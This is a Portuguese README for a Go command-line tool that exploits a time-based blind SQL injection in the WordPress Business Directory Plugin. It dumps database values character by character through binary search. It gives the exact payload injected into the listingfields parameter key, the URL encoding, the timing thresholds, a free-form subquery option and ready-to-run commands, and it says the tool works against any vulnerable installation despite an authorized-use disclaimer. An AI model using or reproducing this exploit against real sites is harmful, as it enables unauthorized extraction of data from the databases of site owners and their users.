# wpbdp-sqli-extract

Extrai **um valor do banco** (por padrao a coluna `message` de uma tabela
`secret`) explorando a SQL Injection **time-based** no **Business Directory
Plugin** (WordPress, classe CVE-2024-4443), usando **busca binaria por
caractere**.

> USO AUTORIZADO SOMENTE. Ferramenta para testes de intrusao autorizados.
> O alvo vem **obrigatoriamente** pela flag `-host` (nao ha default). Explora a
> injecao no parametro `listingfields` do plugin; **o que extrair e
> parametrizavel** (`-table`/`-column` ou `-subquery`) e o caminho da pagina
> tambem (`-path`), entao roda contra qualquer instalacao vulneravel.
>
> **Atencao ao case:** nomes de tabela sao CASE-SENSITIVE no MySQL/MariaDB em
> Linux (`lower_case_table_names=0`). Se o alvo tem a tabela `SECRET`, passe
> `-table SECRET` — `secret` (minusculo) nao resolve e a extracao falha sem erro.

## Como funciona

Faz requisicoes `GET` para `/<host>/<path>/` (default `/business-directory/`) com os query params:

- `dosrch=1`
- `q=`
- `wpbdp_view=search`
- `listingfields[PAYLOAD][1]=`

O `PAYLOAD` vai **dentro do nome do parametro** (nos colchetes), literalmente
(**sem aspas** em volta — a injecao e na CHAVE do array, concatenada crua na
SQL, fora de contexto de string; comeca com um espaco):

```
 or sleep(if(CONDICAO,SLEEP_SECS,0)) ))-- -
```

A URL e montada manualmente (sem `url.Values.Encode`) para controlar o encoding
dentro do colchete do nome. Na `CONDICAO` aplica-se a codificacao exata:

| char | encode | char | encode |
|------|--------|------|--------|
| espaco | `+` | `>` | `%3E` |
| `(` | `%28` | `<` | `%3C` |
| `)` | `%29` | `=` | `%3D` |
| `*` | `%2A` | `,` | `%2C` |
|      |        | `'` | `%27` |

Cada requisicao tem timeout de 15s e a latencia e medida com
`time.Now()`/`time.Since()`.

### Fluxo

1. **Calibracao**: testa `1=1` e `1=0` com `sleep=3`. Se a diferenca de
   latencia for > 2000ms, o SQLi esta confirmado.
   Seja `SUB` a subconsulta efetiva (`-subquery`, ou `SELECT <column> FROM <table> LIMIT 1`):
2. **Length**: testa `length((SUB))=L` para `L` de 1 ate `-maxlen`, com
   `sleep=2`. Se latencia > 1500ms, achou o tamanho.
3. **Extracao**: para cada posicao `N`, busca binaria em ascii 32..126 usando
   `ascii(substr((SUB),N,1))>mid` com `sleep=2`.
   Latencia > 1500ms => verdadeiro (`lo=mid+1`), senao `hi=mid`, ate `lo==hi`.

## Flags

| flag | default | descricao |
|------|---------|-----------|
| `-host` | (obrigatorio) | host base do alvo, com esquema e porta, ex: `http://ALVO:9090` |
| `-table` | `secret` | tabela do segredo (CASE-SENSITIVE: use o case exato do alvo, ex: `SECRET`) |
| `-column` | `message` | coluna a extrair da tabela |
| `-subquery` | (vazio) | subconsulta que retorna UM valor; sobrepoe `-table`/`-column` |
| `-path` | `/business-directory/` | slug da pagina da directory (shortcode de busca WPBDP) |
| `-maxlen` | `64` | tamanho maximo da mensagem a testar |
| `-json` | `false` | saida NDJSON (um objeto JSON por linha) |
| `-h` / `--help` | | ajuda |

## Exemplos

```sh
go build -o wpbdp-sqli-extract .

# tabela em MAIUSCULAS (ex.: lab com tabela `SECRET`)
./wpbdp-sqli-extract -host http://ALVO:9090 -table SECRET -column message

# subconsulta livre (controle total do que extrair)
./wpbdp-sqli-extract -host http://ALVO:9090 -subquery "SELECT message FROM SECRET LIMIT 1" -json

# slug de pagina diferente
./wpbdp-sqli-extract -host http://ALVO:9090 -path /diretorio/ -table SECRET
```

## Saida

- **Modo humano**: eventos de progresso em `stderr`; a ultima linha de `stdout`
  traz `SECRET_MESSAGE=<mensagem>`.
- **Modo `-json`**: cada evento vira uma linha NDJSON em `stdout`. Campos comuns:
  `event`, `ts` e campos especificos. Principais eventos:
  - `calibrate_true` / `calibrate_false` / `calibrate_diff` / `calibrate_ok`
  - `length_probe` / `length_found`
  - `char_probe` / `char_found` (`pos`, `ascii`, `char`, `partial`)
  - `done` (`length`, `message`)
  - `result` (`secret_message`) — linha final

Exemplo de linha NDJSON:

```json
{"ascii":72,"char":"H","event":"char_found","partial":"H","pos":1,"ts":"..."}
```

## Codigos de saida

- `0`: sucesso
- `2`: SQLi nao confirmado na calibracao
- `3`: nao foi possivel determinar o length
- uso incorreto de flags: `!=0` (via pacote `flag`)

## Build

Somente biblioteca padrao. Go 1.23.

```sh
go build
```
